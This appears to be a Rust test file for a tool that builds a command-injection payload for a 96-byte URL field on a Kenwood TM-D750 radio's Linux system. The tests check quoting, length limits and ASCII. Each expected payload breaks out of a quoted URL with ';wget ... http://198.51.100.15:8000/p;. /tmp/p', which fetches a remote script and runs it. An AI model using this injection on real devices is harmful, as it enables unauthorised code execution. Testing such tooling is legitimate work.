//! Tests for the URL payload.

use clap as _;
use cli_console as _;
use kenwood_tmd750 as _;
use kenwood_transport as _;
use rand_core as _;
use serde as _;
use serde_json as _;
use sha2 as _;
use ssh_key as _;
use tempfile as _;
use thiserror as _;
use time as _;
use tiny_http as _;
use tmd750_emu as _;
use tmd750_fw as _;
use tmd750_panel as _;
use tokio as _;
use toml as _;

use std::net::Ipv4Addr;

use tmd750_linux::url::{URL_FIELD_LEN, build_payload};

const IP: Ipv4Addr = Ipv4Addr::new(198, 51, 100, 15);
const PORT: u16 = 8000;

#[test]
fn default_payload_uses_the_local_probe_and_command_loop() {
    let payload = build_payload(None, IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'http://198.51.100.15:8000/x';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p"
    );
    assert_eq!(payload.len(), 82, "the default payload is 82 bytes");
    assert!(payload.len() <= URL_FIELD_LEN, "it fits the 96-byte field");
}

#[test]
fn custom_probe_replaces_only_the_first_url() {
    let probe = "https://example.test/xlx_hostfile.txt";
    let payload = build_payload(Some(probe), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/xlx_hostfile.txt';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p"
    );
    assert!(
        payload.starts_with(&format!("'{probe}'")),
        "the quoted probe comes first"
    );
    assert!(
        payload.contains("http://198.51.100.15:8000/p"),
        "the command loop is still the local server"
    );
}

#[test]
fn custom_probe_shell_metacharacters_are_quoted() {
    let payload = build_payload(Some("https://example.test/a b&c"), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/a b&c';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p"
    );
    let payload = build_payload(Some("https://example.test/it's"), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/it'\\''s';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p"
    );
}

#[test]
fn empty_probe_is_the_default() {
    let default = build_payload(None, IP, PORT).unwrap();
    let empty = build_payload(Some(""), IP, PORT).unwrap();
    assert_eq!(empty, default, "an empty probe means the default");
}

#[test]
fn payload_length_limit_is_96_bytes() {
    let suffix = format!(";wget -qO /tmp/p http://{IP}:{PORT}/p;. /tmp/p");
    let room = URL_FIELD_LEN - suffix.len() - 2;
    let prefix = "http://";
    let probe = format!("{prefix}{}", "a".repeat(room - prefix.len()));
    let exact = format!("'{probe}'{suffix}");
    assert_eq!(exact.len(), URL_FIELD_LEN, "exactly 96 bytes");
    let payload = build_payload(Some(&probe), IP, PORT).unwrap();
    assert_eq!(payload, exact, "96 bytes are accepted");

    let too_long = format!("{prefix}{}", "a".repeat(room - prefix.len() + 1));
    let exact_too_long = format!("'{too_long}'{suffix}");
    assert_eq!(exact_too_long.len(), URL_FIELD_LEN + 1, "97 bytes");
    assert!(
        build_payload(Some(&too_long), IP, PORT).is_err(),
        "97 bytes are refused"
    );
}

#[test]
fn payload_is_printable_ascii() {
    let payload = build_payload(None, IP, PORT).unwrap();
    assert!(
        payload.bytes().all(|byte| (0x20..=0x7e).contains(&byte)),
        "the default payload is printable ASCII"
    );
    for bad in ["http://x/\n", "http://x/\t", "http://x/é", "http://x/\x7f"] {
        assert!(
            build_payload(Some(bad), IP, PORT).is_err(),
            "{bad:?} is not printable ASCII"
        );
    }
}

#[test]
fn a_payload_can_fill_the_field() {
    let suffix = format!(";wget -qO /tmp/p http://{IP}:{PORT}/p;. /tmp/p");
    let room = URL_FIELD_LEN - suffix.len() - 2;
    let probe = format!("http://{}", "a".repeat(room - "http://".len()));
    let payload = build_payload(Some(&probe), IP, PORT).unwrap();
    assert_eq!(payload.len(), URL_FIELD_LEN, "the field is full");
}
